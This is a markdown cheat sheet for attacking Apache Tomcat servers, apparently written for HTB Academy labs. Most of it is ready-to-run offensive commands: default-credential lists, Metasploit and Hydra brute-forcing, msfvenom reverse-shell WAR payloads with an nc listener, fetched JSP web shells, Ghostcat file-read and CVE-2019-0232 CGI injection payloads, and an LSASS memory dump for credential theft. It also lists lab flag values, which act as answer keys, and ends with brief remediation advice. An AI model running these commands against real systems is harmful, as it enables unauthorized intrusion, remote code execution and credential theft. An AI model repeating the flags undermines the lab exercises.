

---

# ⚔️ Ultimate Apache Tomcat Exploitation Cheat Sheet

> **🎯 Objective:** Rapidly identify, authenticate, and exploit Apache Tomcat instances to achieve Remote Code Execution (RCE), leveraging WAR deployments, CGI injection, and AJP misconfigurations.

## 📡 1. Reconnaissance & Fingerprinting
Tomcat rarely runs on standard ports. Always scan for the "Tomcat Four":
* **8080** (HTTP) | **8443** (HTTPS) | **8009** (AJP - Ghostcat) | **8005** (Shutdown)

```bash
# Quick Nmap Sweep
nmap -sV -sC -p 8080,8443,8009,8005 target.inlanefreight.local

# Version Fingerprinting (Error Page Leak)
curl -s http://target:8080/invalid_page_123 | grep -i "Apache Tomcat"
```

---

## 🔑 2. Manager Interface Auth Bypass
Target: `/manager/html` (Uses **HTTP Basic Authentication**)

### Default Credentials Matrix
| Username | Password | Notes |
| :--- | :--- | :--- |
| `tomcat` | `tomcat`, `admin`, `s3cret`, `password` | Most common default |
| `admin` | `admin`, `manager`, `tomcat`, `""` | Often has `manager-gui` |
| `manager` | `manager`, `admin` | Usually restricted |
| `role1` | `role1`, `tomcat` | Legacy default |

### Brute Force Methods
**Method A: Metasploit**
```bash
msfconsole -q
use auxiliary/scanner/http/tomcat_mgr_login
set RHOSTS 10.129.201.58
set RPORT 8180
set VHOST web01.inlanefreight.local
set STOP_ON_SUCCESS true
set PROXIES HTTP:127.0.0.1:8080 # Optional: Route through Burp
run
```

**Method B: Hydra (Fixed Proxy Syntax)**
```bash
# Clear broken proxy vars first!
unset HYDRA_PROXY_HTTP http_proxy https_proxy
export HYDRA_PROXY_HTTP="http://127.0.0.1:8080"

hydra -l tomcat -P /usr/share/wordlists/rockyou.txt \
  http-get://web01.inlanefreight.local:8180/manager/html -I
```

---

## 📦 3. RCE via WAR Deployment (Authenticated)
> [!WARNING] The "404 Trap"
> When you upload `backup.war`, Tomcat extracts it to `/backup/`. If you click the `/backup` link in the GUI, you will get a **404 Not Found** because there is no `index.jsp`. You **must** navigate directly to your payload: `http://target:8080/backup/shell.jsp`.

### Payload Generation & Upload
**Option 1: Msfvenom Reverse Shell (Fastest)**
```bash
# 1. Generate WAR
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.15 LPORT=4443 -f war > backup.war

# 2. Start Listener
nc -lnvp 4443

# 3. Upload via /manager/html GUI -> Click the new app link to trigger.
```

**Option 2: Custom JSP Web Shell (Persistent)**
```bash
# 1. Download/Create cmd.jsp
wget https://raw.githubusercontent.com/tennc/webshell/master/fuzzdb-webshell/jsp/cmd.jsp

# 2. Package into WAR
zip -r backup.war cmd.jsp

# 3. Upload and access directly:
# http://target:8080/backup/cmd.jsp?cmd=id
```

**Option 3: Metasploit Automated Upload**
```bash
use exploit/multi/http/tomcat_mgr_upload
set RHOSTS 10.129.201.58
set HttpUsername tomcat
set HttpPassword admin
set LHOST tun0
run
```

---

## 👻 4. Unauthenticated Exploitation (CVEs)

### CVE-2020-1938: Ghostcat (AJP LFI)
* **Target:** Port `8009` (AJP)
* **Impact:** Read files inside `webapps/` (Cannot read `/etc/passwd`).
* **Goal:** Steal DB creds from `WEB-INF/web.xml` or `application.properties`.

```bash
# Download PoC
wget https://raw.githubusercontent.com/YDHCUI/CNVD-2020-10487-Tomcat-Ajp-lfi/master/tomcat-ajp-lfi.py

# Read high-value targets
python2.7 tomcat-ajp-lfi.py target -p 8009 -f WEB-INF/web.xml
python2.7 tomcat-ajp-lfi.py target -p 8009 -f WEB-INF/classes/application.properties
python2.7 tomcat-ajp-lfi.py target -p 8009 -f META-INF/context.xml
```

### CVE-2019-0232: Windows CGI RCE
* **Target:** Windows Tomcat with CGI enabled (`enableCmdLineArguments=true`).
* **Impact:** RCE as SYSTEM via `.bat` files in `/cgi/`.

**Manual Exploitation (URL Encoded):**
```bash
# Test directory listing
curl "http://target:8080/cgi/cmd.bat?&dir"

# Execute Whoami (Must use full path + URL encoding)
curl "http://target:8080/cgi/cmd.bat?&c%3A%5Cwindows%5Csystem32%5Cwhoami.exe"
```

**Metasploit Exploitation:**
```bash
use exploit/windows/http/tomcat_cgi_cmdlineargs
set RHOSTS target
set TARGETURI /cgi/cmd.bat
set FORCEEXPLOIT true
exploit
```

---

## 🧗 5. Post-Exploitation & Active Directory
Tomcat frequently runs as **SYSTEM** (Windows) or **root** (Linux).

### Windows / AD Context
```cmd
# Check privileges (Look for SeImpersonatePrivilege for Potato attacks)
whoami /priv

# Check for cached Kerberos tickets
klist

# Dump DPAPI / LSASS (If SYSTEM)
procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

### Linux Context
```bash
# Check if running as root
id 

# Hunt for hardcoded DB passwords in webapps
grep -Ri "password" /opt/tomcat/webapps/
cat /opt/tomcat/conf/tomcat-users.xml
```

---

## 🧪 6. HTB Academy Lab Quick-Keys

### Lab: Manager Brute Force & RCE
* **Valid Username:** `tomcat`
* **Valid Password:** `admin` (or `root` depending on lab instance)
* **Flag Path:** `/opt/tomcat/apache-tomcat-10.0.10/webapps/tomcat_flag.txt`
* **Flag Value:** `t0mcat_rc3_ftw!`

### Lab: CGI Command Injection (CVE-2019-0232)
* **Vulnerable App:** `Apache Tomcat/9.0.0.M1` (or `9.0.17`)
* **Port:** `8080`
* **CGI Endpoint:** `/cgi/welcome.bat` (or `/cgi/cmd.bat`)
* **Whoami Payload:** `?&c%3A%5Cwindows%5Csystem32%5Cwhoami.exe`
* **Flag Path:** `C:\Users\Administrator\Desktop\flag.txt`
* **Flag Value:** `f55763d31a8f63ec935abd07aee5d3d0`

---

## 🛡️ 7. Blue Team Remediation (For Reports)
1. **Remove Default Apps:** `rm -rf webapps/{docs,examples,host-manager,manager}`
2. **Restrict Manager GUI:** Add `RemoteAddrValve` to `META-INF/context.xml` to allow only internal IPs.
3. **Disable AJP:** Comment out the `<Connector port="8009" ... />` line in `server.xml` to kill Ghostcat.
4. **Enforce `readonly`:** Ensure `readonly="true"` is set on the Default Servlet in `conf/web.xml` to block HTTP PUT uploads.
5. **Disable CGI Args:** Set `enableCmdLineArguments="false"` in `conf/web.xml` to prevent CVE-2019-0232.